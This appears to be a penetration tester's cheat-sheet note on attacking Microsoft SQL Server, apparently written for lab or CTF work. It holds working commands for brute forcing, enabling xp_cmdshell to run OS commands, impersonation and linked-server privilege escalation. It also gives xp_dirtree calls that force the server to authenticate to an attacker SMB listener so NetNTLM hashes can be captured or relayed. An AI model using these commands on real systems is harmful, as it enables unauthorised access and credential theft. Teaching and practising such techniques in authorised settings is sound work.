---
tags: [pentest, enumeration, mssql, database, recon, windows]
tool: impacket-mssqlclient, nxc, sqsh, nmap
phase: 3
---
# MSSQL Enumeration

Microsoft SQL Server (port 1433). Default `sa` account, xp_cmdshell, and linked servers make this a high-value target.

[[04 - Enumeration/00 - README|Folder index]]

## nmap scripts

```bash
nmap --script ms-sql-info -p 1433 10.10.10.10
nmap --script ms-sql-brute -p 1433 10.10.10.10
nmap --script ms-sql-empty-password -p 1433 10.10.10.10
nmap --script ms-sql-ntlm-info -p 1433 10.10.10.10
```

## Connect with impacket

```bash
impacket-mssqlclient sa:'password'@10.10.10.10
impacket-mssqlclient corp.local/user:'password'@10.10.10.10 -windows-auth
```

## Key enumeration queries

```sql
-- Version
SELECT @@version;

-- Current user
SELECT SYSTEM_USER;
SELECT USER_NAME();

-- Databases
SELECT name FROM sys.databases;

-- Current database
SELECT DB_NAME();

-- Tables
SELECT * FROM information_schema.tables;

-- Is sysadmin?
SELECT IS_SRVROLEMEMBER('sysadmin');

-- Linked servers
EXEC sp_linkedservers;
SELECT * FROM openquery("linked_server", 'SELECT @@version');
```

## Enable xp_cmdshell (if sysadmin)

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

## Auth model (important)

MSSQL accepts two login types:
- **SQL Server logins** — accounts that live inside the DB (e.g. `sa`). Local to the instance.
- **Windows auth** — OS/domain accounts mapped to SQL logins.

With impacket, `-windows-auth` (or domain creds) = Windows login; without it you get a **SQL login**. Standalone boxes typically use SQL logins, so try without `-windows-auth` first.

## Connect — other clients

```bash
# NetExec — fast auth check, query, or command
nxc mssql 10.10.10.10 -u user -p 'pass'
nxc mssql 10.10.10.10 -u user -p 'pass' --local-auth          # force SQL login
nxc mssql 10.10.10.10 -u user -p 'pass' -q 'SELECT @@version'
nxc mssql 10.10.10.10 -u user -p 'pass' -x 'whoami'           # via xp_cmdshell

# sqsh / sqlcmd
sqsh -S 10.10.10.10 -U user -P 'pass'
```

## impacket-mssqlclient built-in helpers

Once in the `SQL>` prompt, these save you typing raw SQL:

```
enum_impersonate        # who you can EXECUTE AS
enum_links              # linked servers
use_link [SERVER]       # pivot context onto a linked server
exec_as_login [login]   # impersonate a server login
exec_as_user  [user]    # impersonate a db user
enable_xp_cmdshell
xp_cmdshell whoami
```

## Impersonation (EXECUTE AS)

A login can be granted `IMPERSONATE` on another login. If a low-priv login can impersonate a sysadmin, you inherit their rights.

```sql
-- Who can I impersonate?
SELECT distinct b.name FROM sys.server_permissions a
 INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
 WHERE a.permission_name = 'IMPERSONATE';

-- Borrow the login, act, then drop back
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER;                     -- confirm context switched
SELECT IS_SRVROLEMEMBER('sysadmin');    -- now 1?
REVERT;
```

## Linked servers — abuse

A linked server is a configured trust to another SQL instance. If the link runs under a high-priv context, you execute there.

```sql
EXEC sp_linkedservers;                              -- list links
SELECT srvname, isremote FROM sys.sysservers;

-- Query across the link
SELECT * FROM OPENQUERY("LINKED\SRV", 'SELECT @@version; SELECT SYSTEM_USER');

-- Execute arbitrary SQL AT the link (needs "RPC Out" enabled on the link)
EXEC ('SELECT IS_SRVROLEMEMBER(''sysadmin'')') AT [LINKED\SRV];
```

Links can chain — hop link -> link, and the remote context is often more privileged than where you started. Combine with impersonation.

## Coerce a NetNTLM hash (no sysadmin required)

Make the SQL service account authenticate to your SMB listener, then capture/relay its NetNTLMv2.

```sql
EXEC master..xp_dirtree '\\10.10.15.209\x', 1, 1;
EXEC master..xp_subdirs '\\10.10.15.209\x';
EXEC master..xp_fileexist '\\10.10.15.209\x';
```

Catch it with `responder -I tun0` (crack) or `ntlmrelayx` (relay).

## Typical priv-esc flow

1. Auth as a low-priv SQL login.
2. `SELECT IS_SRVROLEMEMBER('sysadmin')` — already admin? go straight to xp_cmdshell.
3. If not: `enum_impersonate` and `enum_links`.
4. Chain impersonation / linked-server hops until you land in a sysadmin context.
5. Enable + run xp_cmdshell -> command execution -> reverse shell.
6. As the SQL service account you usually hold **SeImpersonatePrivilege** -> potato attack -> SYSTEM.

## See also

- [[34 - MySQL Enumeration]] — MySQL equivalent
- [[05 - NetExec (nxc)]] — `nxc mssql` for spray/enum
